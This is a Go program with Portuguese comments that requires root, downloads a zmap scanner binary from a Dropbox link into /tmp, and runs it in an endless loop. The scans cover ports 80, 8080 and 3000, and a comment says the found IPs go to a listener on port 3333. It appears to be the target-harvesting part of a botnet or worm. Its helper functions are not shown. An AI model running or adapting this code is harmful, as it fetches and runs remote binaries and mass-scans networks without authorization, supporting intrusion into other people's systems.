package main



import (

"time"
"os/exec"
"os"
"fmt"
"io/ioutil"
"net/http"
"strings"
)

//auto detect the outbound interface name and its mac

func get_iface_mac() (string, string) {

 //default route interface
 out , _ := exec.Command("sh" , "-c" , "ip route | grep -E '^default' | awk '{print $5}' | head -1").CombinedOutput()
 iface := strings.TrimSpace(string(out))

 //fallback: first real nic (no lo / docker / veth / bridge)
 if iface == "" {
 out2 , _ := exec.Command("sh" , "-c" , "ip -o link show | awk -F': ' '{print $2}' | grep -vE '^(lo|docker|veth|br-|virbr|kube|cni|flannel)' | head -1").CombinedOutput()
 iface = strings.TrimSpace(string(out2))
 }

 if iface == "" { return "", "" }

 out3 , _ := exec.Command("sh" , "-c" , "cat /sys/class/net/" + iface + "/address").CombinedOutput()
 mac := strings.TrimSpace(string(out3))

 return iface , mac

}


//down and executa zmap to send ips to port 3333

func on_zmap(){

z :=  http.Client{}
req , err_get := z.Get("https://www.dropbox.com/scl/fi/iv7pi2ws2b4lv8o209qjx/zmap_x64?rlkey=okkfcx8465w11t61221ypneju&st=vnjvo87j&dl=1")
 
if err_get != nil { fmt.Println("erro em abaixa o zmap saindo ..") ; os.Exit(0) } //zmap not down

z_byte  , err_rd := ioutil.ReadAll( req.Body  )
if err_rd != nil {return}

//req_str := string(z_byte)
 
ioutil.WriteFile("/tmp/z", z_byte , 0777)

//auto detect interface and mac
iface , mac := get_iface_mac()
if iface == "" { fmt.Println("erro detectando interface ...") ; return }
fmt.Println("interface: " + iface + "  mac: " + mac)

fmt.Println("executando o zmap ...")

my_ports := []string  {

"8080" ,
"80",
"3000",

}


for p := 0 ; p <  len(my_ports); p++ {

cmd_zmap := fmt.Sprintf("cd /tmp ; echo %s  > port.txt ; timeout 10   ./z  -i %s -B 10M -p  %s" ,  my_ports[p] , iface , my_ports[p])

//fmt.Println(cmd_zmap)

zm := exec.Command("sh" , "-c"  , cmd_zmap) 

out_z ,  err_co := zm.CombinedOutput()
  

if  err_co != nil { fmt.Println("erro na execucao do zmap");  fmt.Println(string(out_z)) ; return }





}

}




func main(){

//verify if is root

uid := is_root()

if uid == 0 { fmt.Println("root ok") 

} else { fmt.Println("user not root exit ....."); os.Exit(0) }
//

go  recv()  //bind in port 3333
 

zm:

on_zmap()

goto zm

 




time.Sleep(10000 * time.Second)

}



 
